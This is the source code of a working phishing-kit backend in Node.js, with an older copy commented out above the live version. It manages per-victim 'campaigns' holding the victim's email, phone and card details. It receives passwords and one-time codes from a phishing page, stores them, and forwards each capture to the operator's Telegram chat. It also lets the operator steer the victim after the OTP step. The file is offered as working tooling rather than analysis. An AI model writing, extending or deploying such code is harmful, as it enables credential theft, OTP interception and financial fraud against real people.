
// const express = require('express');
// const cors = require('cors');
// const bodyParser = require('body-parser');
// const path = require('path');
// const { v4: uuidv4 } = require('uuid');
// require('dotenv').config();

// const tgb = require('node-telegram-bot-api');
// const TelegramBot = tgb.default ? tgb.default : tgb; 
// const mongoose = require('mongoose');

// const app = express();
// const PORT = process.env.PORT || 3000;

// app.use(cors());
// app.use(bodyParser.json());
// app.set('trust proxy', 1);

// // --- MONGODB CONNECTION ---
// const connectDB = async () => {
//     try {
//         await mongoose.connect(process.env.DATABASE_URL);
//         console.log('✅ MongoDB Connected');
//     } catch (err) {
//         console.error('❌ MongoDB Connection Error:', err.message);
//     }
// };

// // --- DATABASE MODELS ---
// const CampaignSchema = new mongoose.Schema({
//     id: String,
//     email: String,
//     phoneNumber: { type: String, default: '' },
//     cardType: String,
//     last4: String,
//     createdAt: { type: Date, default: Date.now },
//     postOtpAction: { type: String, default: null } 
// });

// const LogSchema = new mongoose.Schema({
//     id: String,
//     uid: String,
//     ip: String,
//     type: String,
//     data: Object,
//     targetName: String,
//     timestamp: Date
// });

// const campaignsModel = mongoose.model('Campaign', CampaignSchema);
// const logsModel = mongoose.model('Log', LogSchema);

// const configSchema = new mongoose.Schema({
//     botToken: String,
//     chatId: String,
//     postOtpAction: { type: String, default: 'success' } 
// });
// const configModel = mongoose.model('Config', configSchema);

// let bot = null;

// const escapeMarkdown = (text) => {
//     if (!text) return '';
//     return text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&');
// };

// const initBot = async () => {
//     try {
//         const config = await configModel.findOne();
//         if (config && config.botToken) {
//             bot = new TelegramBot(config.botToken, { polling: false });
//             console.log('✅ Bot Initialized');
//         }
//     } catch (e) {
//         console.error('Bot Init Exception:', e.message);
//     }
// };

// // ==========================================
// // --- ROUTES (FIXED TO FIX 404 ERRORS) ---
// // ==========================================

// app.post('/api/admin/login', (req, res) => {
//     res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
// });

// // ✅ FIXED: Missing GET Config
// app.get('/api/admin/config', async (req, res) => {
//     try {
//         const config = await configModel.findOne();
//         if (config) res.json(config);
//         else res.json({ postOtpAction: 'success' });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // ✅ FIXED: Missing POST Config
// app.post('/api/admin/config', async (req, res) => {
//     try {
//         const { botToken, chatId, postOtpAction } = req.body;
//         await configModel.findOneAndUpdate(
//             {}, 
//             { botToken, chatId, postOtpAction }, 
//             { upsert: true, new: true }
//         );
//         await initBot();
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // ✅ FIXED: Missing GET Campaigns (Fixes your 404 error)
// app.get('/api/admin/campaigns', async (req, res) => {
//     try {
//         const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
//         res.json(campaigns);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // ✅ FIXED: Missing GET Logs (Fixes your 404 error)
// app.get('/api/admin/logs', async (req, res) => {
//     try {
//         const logs = await logsModel.find().sort({ timestamp: -1 });
//         res.json(logs);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // Delete Routes
// app.delete('/api/admin/campaign/:id', async (req, res) => {
//     try {
//         await campaignsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.delete('/api/admin/logs/:id', async (req, res) => {
//     try {
//         await logsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // Create Campaign
// app.post('/api/admin/campaign', async (req, res) => {
//     try {
//         const { email, phoneNumber, cardType, last4 } = req.body;
//         const newCampaign = new campaignsModel({
//             id: uuidv4().substring(0, 8),
//             email,
//             phoneNumber,
//             cardType,
//             last4
//         });
        
//         await newCampaign.save();
//         console.log('📝 New Campaign Created:', newCampaign.id);
//         res.json({ success: true, id: newCampaign.id });
//     } catch (err) {
//         console.error('📝 Save Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // ✅ CRITICAL: Missing Endpoint for Admin Decision
// app.post('/api/admin/campaign/:id/behavior', async (req, res) => {
//     try {
//         const { id } = req.params;
//         const { postOtpAction } = req.body;
        
//         console.log(`⚡ Admin Decision: User ${id} Action -> ${postOtpAction}`);
        
//         const updated = await campaignsModel.updateOne({ id }, { postOtpAction });
        
//         if (updated.modifiedCount > 0) {
//             res.json({ success: true });
//         } else {
//             res.status(404).json({ success: false, error: 'Campaign not found' });
//         }
//     } catch (err) {
//         console.error("Update Error:", err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // ✅ CRITICAL: Missing Endpoint for User Polling
// app.get('/api/target/:uid', async (req, res) => {
//     try {
//         const campaign = await campaignsModel.findOne({ id: req.params.uid });
//         if (!campaign) {
//             return res.json({ email: '', phoneNumber: '', cardType: '', last4: '', postOtpAction: 'success' });
//         }

//         const globalConfig = await configModel.findOne();
//         const globalAction = globalConfig?.postOtpAction || 'success';
        
//         // Priority: User Specific Setting > Global Default
//         const userAction = campaign?.postOtpAction || globalAction;

//         console.log(`🔍 User ${uid} requested target. Action: ${userAction}`);

//         res.json({
//             email: campaign?.email || '',
//             phoneNumber: campaign?.phoneNumber || '',
//             cardType: campaign?.cardType || '',
//             last4: campaign?.last4 || '',
//             postOtpAction: userAction 
//         });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // Track Logic
// app.post('/api/track/:uid', async (req, res) => {
//     try {
//         const { uid } = req.params;
//         const { type, data } = req.body || {};
        
//         console.log(`👁️ ${type} received for UID: ${uid}`);

//         const campaign = await campaignsModel.findOne({ id: uid });
//         const targetDisplayName = campaign?.phoneNumber || campaign?.email || 'Unknown';
        
//         const newLog = new logsModel({
//             id: Date.now().toString(),
//             uid,
//             ip: req.ip || 'Unknown',
//             type: type || 'UNKNOWN',
//             data: data || {},
//             targetName: targetDisplayName,
//             timestamp: new Date()
//         });
//         await newLog.save();

//         // --- TELEGRAM ALERTS ---
//         const config = await configModel.findOne();
//         if (bot && config?.chatId) {
//             const safeEmail = escapeMarkdown(campaign?.email || '');
//             const safePhone = escapeMarkdown(campaign?.phoneNumber || '');
//             const targetMsg = safePhone || safeEmail || uid;
            
//             let msg = `🎯 Target: *${targetMsg}*\n` +
//                       `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n\n`;

//             if (type === 'LOGIN_ATTEMPT') {
//                 msg += `🔐 **Login Captured**\n` +
//                        `📧 Email: *${escapeMarkdown(data.email)}*\n` +
//                        `🔑 Pass: *${escapeMarkdown(data.password)}*\n` +
//                        `🔢 Attempt #: *${data.attempt}*`;
//             } else if (type === 'OTP_VERIFY') {
//                 msg += `🔢 **OTP Captured**\n` +
//                        `💠 Code: *${escapeMarkdown(data.code)}*`;
//             }

//             bot.sendMessage(config.chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
//         }

//         res.json({ success: true });
//     } catch (err) {
//         console.error('Track Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // Initialize
// mongoose.connect(process.env.DATABASE_URL)
//     .then(() => {
//         console.log('✅ Connected to MongoDB');
//         initBot();
//     })
//     .catch(err => console.error('❌ MongoDB Error:', err));

// app.listen(PORT, () => {
//     console.log(`✅ Server running on PORT ${PORT}`);
// });

const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');
const { v4: uuidv4 } = require('uuid');
const tgb = require('node-telegram-bot-api');
const TelegramBot = tgb.default ? tgb.default : tgb;
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;

// --- MIDDLEWARE ---
app.use(cors());
app.use(bodyParser.json());
app.set('trust proxy', 1);

// --- DATABASE MODELS ---
const CampaignSchema = new mongoose.Schema({
    id: String,
    email: String,
    phoneNumber: { type: String, default: '' },
    cardType: String,
    last4: String,
    createdAt: { type: Date, default: Date.now },
    postOtpAction: { type: String, default: null } // Field to store admin decision
});

const LogSchema = new mongoose.Schema({
    id: String,
    uid: String,
    ip: String,
    type: String,
    data: Object,
    targetName: String,
    timestamp: Date
});

const configSchema = new mongoose.Schema({
    botToken: String,
    chatId: String,
    postOtpAction: { type: String, default: 'success' }
});

const campaignsModel = mongoose.model('Campaign', CampaignSchema);
const logsModel = mongoose.model('Log', LogSchema);
const configModel = mongoose.model('Config', configSchema);

// --- HELPERS & BOT SETUP ---
let bot = null;

const escapeMarkdown = (text) => {
    return text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';
};

const initBot = async () => {
    try {
        const config = await configModel.findOne();
        if (config && config.botToken) {
            bot = new TelegramBot(config.botToken, { polling: false });
            console.log('✅ Telegram Bot Initialized');
        }
    } catch (e) {
        console.error('Bot Init Exception:', e.message);
    }
};

// --- DATABASE CONNECTION ---
mongoose.connect(process.env.DATABASE_URL)
    .then(() => {
        console.log('✅ Connected to MongoDB');
        initBot();
    })
    .catch(err => console.error('❌ MongoDB Error:', err));

// ==========================================
// --- ROUTES ---
// ==========================================

// 1. Admin Login
app.post('/api/admin/login', (req, res) => {
    res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
});

// 2. Admin Config (Get & Save Telegram settings)
app.get('/api/admin/config', async (req, res) => {
    try {
        const config = await configModel.findOne();
        res.json(config || { postOtpAction: 'success' });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/admin/config', async (req, res) => {
    try {
        await configModel.findOneAndUpdate(
            {}, 
            { botToken: req.body.botToken, chatId: req.body.chatId, postOtpAction: req.body.postOtpAction }, 
            { upsert: true, new: true }
        );
        await initBot();
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 3. Campaign Management
app.get('/api/admin/campaigns', async (req, res) => {
    try {
        const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
        res.json(campaigns);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/admin/campaign', async (req, res) => {
    try {
        const { email, phoneNumber, cardType, last4 } = req.body;
        const newCampaign = new campaignsModel({
            id: uuidv4().substring(0, 8),
            email,
            phoneNumber,
            cardType,
            last4
        });
        await newCampaign.save();
        console.log('📝 New Campaign Created:', newCampaign.id);
        res.json({ success: true, id: newCampaign.id });
    } catch (err) {
        console.error('Save Error:', err);
        res.status(500).json({ error: err.message });
    }
});

app.delete('/api/admin/campaign/:id', async (req, res) => {
    try {
        await campaignsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 4. Behavior Decision (Admin decides OTP Action)
// 🔥 CRITICAL ENDPOINT FOR OTP LOGIC
app.post('/api/admin/campaign/:id/behavior', async (req, res) => {
    try {
        const { id } = req.params;
        const { postOtpAction } = req.body;
        
        console.log(`⚡ Admin Decision: User ${id} Action -> ${postOtpAction}`);
        
        const result = await campaignsModel.updateOne({ id }, { postOtpAction });
        
        if (result.modifiedCount > 0 || result.matchedCount > 0) {
            console.log(`✅ Update Saved`);
            res.json({ success: true });
        } else {
            console.log(`❌ Campaign not found or no changes`);
            res.json({ success: false, error: 'Campaign not found' });
        }
    } catch (err) {
        console.error("Update Error:", err);
        res.status(500).json({ error: err.message });
    }
});

// 5. Admin Logs
app.get('/api/admin/logs', async (req, res) => {
    try {
        const logs = await logsModel.find().sort({ timestamp: -1 });
        res.json(logs);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.delete('/api/admin/logs/:id', async (req, res) => {
    try {
        await logsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 6. Client Polling (User asks for Target Config)
app.get('/api/target/:uid', async (req, res) => {
    try {
        const campaign = await campaignsModel.findOne({ id: req.params.uid });
        if (!campaign) {
            return res.json({ postOtpAction: 'success' });
        }

        const globalConfig = await configModel.findOne();
        // Priority: User Specific Setting > Global Default
        const userAction = campaign.postOtpAction || globalConfig?.postOtpAction || 'success';
        
        console.log(`🔍 User ${req.params.uid} requested target. Action: ${userAction}`);

        res.json({
            email: campaign.email || '',
            phoneNumber: campaign.phoneNumber || '',
            cardType: campaign.cardType || '',
            last4: campaign.last4 || '',
            postOtpAction: userAction
        });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 7. Client Tracking (User logs events)
app.post('/api/track/:uid', async (req, res) => {
    try {
        const realUid = req.params.uid;
        const bodyData = req.body || {};
        const { type, data } = bodyData;
        
        const campaign = await campaignsModel.findOne({ id: realUid });
        const targetName = campaign?.phoneNumber || campaign?.email || 'Unknown';
        
        const newLog = new logsModel({
            id: Date.now().toString(),
            uid: realUid,
            ip: req.ip || 'Unknown',
            type: type || 'UNKNOWN',
            data: data || {},
            targetName: targetName,
            timestamp: new Date()
        });
        await newLog.save();

        // --- TELEGRAM ALERTS ---
        const config = await configModel.findOne();
        if (bot && (config?.chatId || process.env.TELEGRAM_CHAT_ID)) {
            const safeEmail = escapeMarkdown(campaign?.email || '');
            const targetMsg = safeEmail || targetName || realUid;
            
            let msg = `🎯 Target: *${targetMsg}*\n` +
                      `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n\n`;

            if (type === 'LOGIN_ATTEMPT') {
                msg += `🔐 **Login Captured**\n` +
                       `📧 Email: *${escapeMarkdown(data?.email || 'N/A')}*\n` +
                       `🔑 Pass: *${escapeMarkdown(data?.password || 'N/A')}*\n` +
                       `🔢 Attempt #: *${data?.attempt || '1'}*`;
            } else if (type === 'OTP_VERIFY') {
                msg += `🔢 **OTP Captured**\n` +
                       `💠 Code: *${escapeMarkdown(data?.code || 'N/A')}*`;
            }

            const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
            bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
        }

        res.json({ success: true });
    } catch (err) {
        console.error('Track Error:', err);
        res.status(500).json({ error: err.message });
    }
});

// --- START SERVER ---
app.listen(PORT, () => {
    console.log(`✅ Server running on PORT ${PORT}`);
});
